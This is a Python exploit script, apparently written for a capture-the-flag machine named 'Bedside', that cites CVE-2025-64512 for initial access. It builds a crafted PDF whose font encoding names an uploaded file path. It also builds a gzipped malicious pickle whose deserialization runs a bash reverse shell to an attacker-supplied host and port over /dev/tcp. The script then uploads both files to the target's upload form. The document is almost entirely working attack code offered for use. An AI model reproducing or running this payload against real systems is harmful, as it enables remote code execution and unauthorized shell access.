#!/usr/bin/python3

#~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
#        f00hold.py - script for initial access to the Bedside machine   
#~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
#
#   ~> Author: netgl1tch
#   ~> CVE-2025-64512 
#
#-------------------------------------------------------------------------------
#   Usage:
#
#       ~$ f00tho1d.py -eh <Attacker_IP> -ep <Attacker_Port>
#

import gzip
import pickle
import argparse
import requests


#~~~~~ Arguments
def parse_arguments():
    parser = argparse.ArgumentParser(
        prog="f00tho1d",    
        description="Bedside HTB. Initial Foothold Provider"
    )

    parser.add_argument("-eh", "--ev1l-host", type=str, help="IP of the attaker host. Reverse Shell", required=True)
    parser.add_argument("-ep", "--ev1l-port", type=int, help="Listetning port on the attacker machine. Reverse Shell", required=True)

    return parser.parse_args()


#~~~~~ gen_ev1l-typed functions
def gen_ev1l_pdf():
    # .pickle.gz will be added by the pdf2txt.py script.
    PICKLEGZ_PATH = "/var/www/research.bedside.htb/uploads/ev1l".replace('/', '#2F')

    pdf_content = f"""%PDF-1.4
1 0 obj
<<
/Type /Catalog
/Pages 2 0 R
>>
endobj
2 0 obj
<<
/Type /Pages
/Kids [3 0 R]
/Count 1
>>
endobj
3 0 obj
<<
/Type /Page
/Parent 2 0 R
/MediaBox [0 0 612 792]
/Contents 4 0 R
/Resources
<<
/Font
<<
/F1 5 0 R
>>
>>
>>
endobj
4 0 obj
<<
/Length 44
>>
stream
BT
/F1 12 Tf
100 700 Td
(Malicious PDF) Tj
ET
endstream
endobj
5 0 obj
<<
/Type /Font
/Subtype /Type0
/BaseFont /MaliciousFont-Identity-H
/Encoding /{PICKLEGZ_PATH}
/DescendantFonts [6 0 R]
>>
endobj
6 0 obj
<<
/Type /Font
/Subtype /CIDFontType2
/BaseFont /MaliciousFont
/CIDSystemInfo
<<
/Registry (Adobe)
/Ordering (Identity)
/Supplement 0
>>
/FontDescriptor 7 0 R
>>
endobj
7 0 obj
<<
/Type /FontDescriptor
/FontName /MaliciousFont
/Flags 4
/FontBBox [-1000 -1000 1000 1000]
/ItalicAngle 0
/Ascent 1000
/Descent -200
/CapHeight 800
/StemV 80
>>
endobj
xref
0 8
0000000000 65535 f
0000000009 00000 n
0000000058 00000 n
0000000115 00000 n
0000000274 00000 n
0000000370 00000 n
0000000503 00000 n
0000000673 00000 n
trailer
<<
/Size 8
/Root 1 0 R
>>
startxref
871
%%EOF"""

    return pdf_content.encode()

def gen_ev1l_picklegz(host, port):

    class Ev1lPickle():
        def __init__(self, command):
            self.command = command

        def __reduce__(self):
            os_module = __import__("os")
            return ( os_module.system, (self.command, ) )

    command = f"bash -c 'bash -i >& /dev/tcp/{host}/{port} 0>&1'"
    print(f"\t-> Command: {command}")

    return gzip.compress( pickle.dumps( Ev1lPickle(command) ) )


#~~~~~ Upload research.bedside.htb
def upload_files(files, url):
    
    print("Uploading files...")

    with requests.Session() as session:
        for name, file in files.items():
            res = session.post(
                url,
                files={
                    "uploadFile": (
                        name,
                        file["content"],
                        file["content_type"]
                    )
                },
                timeout=30
            )

            print(f"\t-> {name}")
            res.raise_for_status()
        

#~~~~~ Main
def main(args):
    # Variables ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    HOST        =   args.ev1l_host
    PORT        =   args.ev1l_port

    TARGET      =  "http://research.bedside.htb"

    # Generate ev1l.pickle.gz ~~~~~~~~~~~~~~~~~~
    print(f"Generating ev1l.pickle.gz...")
    ev1l_picklegz = gen_ev1l_picklegz(HOST, PORT)

    # Generate ev1l.pdf ~~~~~~~~~~~~~~~~~~~~~~~~
    print(f"Generating ev1l.pdf...")
    ev1l_pdf = gen_ev1l_pdf()

    ev1l_files = {
        "ev1l.pdf": {
            "content": ev1l_pdf,
            "content_type": "application/pdf"
        },
        "ev1l.pickle.gz": {
            "content": ev1l_picklegz,
            "content_type": "application/gzip"
        }, 
    }

    # Upload files ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    upload_files(ev1l_files, TARGET)

    # The End ~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
    print("Everything is OK.\n\n[!] Wait a little while to get a revshell\nBye ^w^")
    return 0


if __name__=="__main__":    
    args = parse_arguments()
    print("[!] Do not forget to run a listener\n")
    main(args)
